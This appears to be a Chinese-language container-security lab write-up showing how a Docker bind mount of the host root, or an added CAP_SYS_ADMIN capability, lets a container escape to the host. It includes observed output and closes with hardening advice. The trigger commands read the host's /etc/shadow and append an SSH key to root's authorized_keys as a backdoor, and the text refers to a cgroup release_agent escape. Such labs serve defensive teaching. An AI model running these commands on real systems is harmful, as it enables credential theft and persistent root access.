# 场景 3：危险的绑定挂载 / 多余的 capabilities

本场景演示两类"看起来没开特权、实则已等于宿主 root"的常见配置错误。

---

## 3A：危险的 `-v` 绑定挂载

### 原理说明

Docker 的 `-v`（bind mount）会把**宿主的任意路径**原样挂进容器，不经过任何隔离。常见误用：

- `-v /:/host`（把整个宿主根挂进来，最极端）；
- `-v /etc:/etc-host`、`-v /root:/root`、`-v /var/run:/var/run`（挂敏感目录）；
- `-v /:/host:ro` 以为只读就安全——仍能读走 `/etc/shadow`、SSH 私钥、云厂商凭据等。

**这不需要任何特权或 capability**，只是一个启动参数写错，容器就能读写宿主文件系统。

### 触发命令

```bash
docker run --rm -v /:/host alpine:latest sh -c '
  head -2 /host/etc/shadow            # 拿宿主账号哈希
  echo pubkey >> /host/root/.ssh/authorized_keys   # 写后门（示意）
'
```

### 观察到的逃逸效果

```
=== 场景3A：危险的 -v 绑定挂载（无需任何特权/capability） ===
[容器内] 没有 --privileged、没加任何 cap，只是启动时 -v /:/host。
[容器内] 读宿主 /etc/shadow 前两行（拿到宿主账号哈希）：
root:*:20806:0:99999:7:::
daemon:*:20806:0:99999:7:::
[容器内] 读宿主标记文件：HOST-SECRET-1798538460-31129
=== 宿主侧验证（3A） ===
[+] 宿主上出现容器写入的文件： escaped-via-bind-mount-1798538460
```

### 为什么会这样

bind mount 是内核的 mount 机制，容器只是换了个挂载点看同一份宿主数据，隔离层面**压根没有边界**。容器内的 uid 0 直接映射成宿主 uid 0（未开 userns 时），所以对宿主文件拥有 root 权限。

---

## 3B：多余的 capability —— 一个 `CAP_SYS_ADMIN` 就够了

### 原理说明

很多人以为"没加 `--privileged` 就安全"。但单独 `--cap-add=SYS_ADMIN` 授予的 `CAP_SYS_ADMIN` 被称为"**新的 root**"——它允许 `mount` 等大量特权操作。注意：Docker 默认 seccomp profile 是**按 capability 条件放行** `mount` 的，所以**即便不关 seccomp**，只要容器持有 `CAP_SYS_ADMIN`，`mount` 系统调用就会被放行，场景 1B 的 cgroup `release_agent` 逃逸即可复现。

> 说明：非特权容器的 `/dev` 里**看不到宿主块设备**（device cgroup 仍在限制），所以这条路径不走"挂宿主磁盘"，而走"挂 cgroupfs + release_agent"，无需任何块设备。

### 触发命令

```bash
# 对照：默认容器挂 cgroup 被拒
docker run --rm alpine:latest sh -c 'mount -t cgroup -o rdma cgroup /tmp/cg'   # permission denied

# 仅加一个能力即可逃逸（seccomp 保持默认开启）
docker run --rm --cap-add=SYS_ADMIN alpine:latest sh -c '<场景1B 的 release_agent 利用>'
```

### 观察到的逃逸效果

```
--- 对照①：默认容器（无 SYS_ADMIN）尝试挂 cgroup 会被拒绝 ---
mount: permission denied (are you root?)
默认容器 CapEff：00000000a80425fb

--- 对照②：仅 --cap-add=SYS_ADMIN（seccomp 仍为默认，未关闭）即可 release_agent 逃逸 ---
[容器内] CapEff：00000000a82425fb （比默认多了 CAP_SYS_ADMIN 位）
[容器内] Seccomp 状态：2 （2=仍启用默认过滤，并未关闭）
=== 宿主侧验证（3B） ===
[+] 仅靠一个 SYS_ADMIN 能力即在宿主执行命令成功： cap-sysadmin-escape-vm-1798538461
```

对比两行 `CapEff`（`a80425fb` → `a82425fb`）可以看到，差别正是多出来的 `CAP_SYS_ADMIN`（第 21 位），而这一个比特就足以逃逸。

### 为什么会这样

- `CAP_SYS_ADMIN` 覆盖的特权操作面极广（mount、setns、pivot_root、cgroup 操作……），几乎等于半个 root，长期是容器逃逸研究的重灾区。
- Docker 默认 seccomp 对 `mount` 的放行条件就是"进程拥有 `CAP_SYS_ADMIN`"，于是加这个 cap 等于同时解锁了 `mount`，再叠加 cgroup v1 的 `release_agent` 即可逃逸。

### 如何防御

1. **最小权限**：`--cap-drop=ALL`，只 `--cap-add` 真正需要的那几个；**绝不**随手加 `SYS_ADMIN`。
2. 绝不要用 `-v /`、`-v /etc`、`-v /root`、`-v /var/run` 这类宿主敏感路径挂载；需要共享数据就用专门的子目录或 docker volume。
3. 坚持 **cgroup v2**（消除 release_agent 利用面）+ 默认 **seccomp/AppArmor** 开启。
4. 开启 **userns-remap**，让容器 root 不等于宿主 root，降低 bind mount 的危害。
5. 编排层用 Pod Security Standards / OPA / Kyverno 禁止危险 `hostPath` 挂载与 `SYS_ADMIN` 等能力。

## 清理

```bash
sudo ../../scripts/cleanup.sh
```
